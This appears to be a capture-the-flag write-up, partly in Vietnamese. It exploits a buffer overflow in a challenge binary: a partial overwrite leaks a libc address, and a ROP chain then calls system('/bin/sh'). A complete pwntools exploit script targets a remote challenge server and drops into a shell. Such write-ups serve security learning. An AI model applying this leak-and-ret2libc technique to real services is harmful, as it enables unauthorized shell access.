### Leak Libc
```py
while(1):
    p = process([exe.path])
    p.sendafter(b'Feedback: ',b'A'*192 + p8(0x68))
    p.recvuntil(b'  Ten    : ')
    libc_leak = u64(p.recvn(6) + b'\0\0')
    log.info("LIBC lEAK: " + hex(libc_leak))
    libc.address = libc_leak - 0x87eba
    true_libc = (libc.address%0x1000==0)

    if true_libc:
        break
    p.close()
```

<img width="507" height="77" alt="Screenshot 2027-01-02 231552" src="https://github.com/user-attachments/assets/0fc648d9-963c-40c8-ab44-d6b6e5b52727" />

- Vì libc base có 12 bit đầu là 0 nên chắc chắn nó sẽ chia hết cho 0x1000
- Leak được libc rồi thì việc còn lại là nhảy vào system thôi


### Return to system

```py
pop_rdi = 0x000000000010f84b + libc.address
ret = 0x0000000000028a92 + libc.address

payload = b'A'*192 
payload += p64(0)
payload += p64(pop_rdi)
payload += p64(next(libc.search(b'/bin/sh')))
payload += p64(ret)
payload += p64(libc.sym['system'])
```

<img width="810" height="218" alt="Screenshot 2027-01-02 232123" src="https://github.com/user-attachments/assets/08023825-0bcf-4841-80df-4670214bbf38" />


# Script
```py
#!/usr/bin/env python3

from pwn import *

exe = ELF("chall_patched",checksec=False)
libc = ELF("./libc.so.6",checksec=False)
ld = ELF("./ld-linux-x86-64.so.2",checksec=False)

context.binary = exe
# p = process([exe.path])
if args.GDB:
    gdb.attach(p,gdbscript='''
        b*show_profile+348
        c
        ''')


while(1):
    p = remote("62.171.183.36", 30016)
    #p = process([exe.path])
    p.sendafter(b'Feedback: ',b'A'*192 + p8(0x68))
    p.recvuntil(b'  Ten    : ')
    libc_leak = u64(p.recvn(6) + b'\0\0')
    log.info("LIBC lEAK: " + hex(libc_leak))
    libc.address = libc_leak - 0x87eba
    log.info("LIBC BASE: " + hex(libc.address))
    true_libc = (libc.address%0x1000==0)

    if true_libc:
        break
    p.close()

pop_rdi = 0x000000000010f84b + libc.address
ret = 0x0000000000028a92 + libc.address

payload = b'A'*192 
payload += p64(0)
payload += p64(pop_rdi)
payload += p64(next(libc.search(b'/bin/sh')))
payload += p64(ret)
payload += p64(libc.sym['system'])

p.sendafter(b'Xac nhan: ', payload)
p.interactive()
```

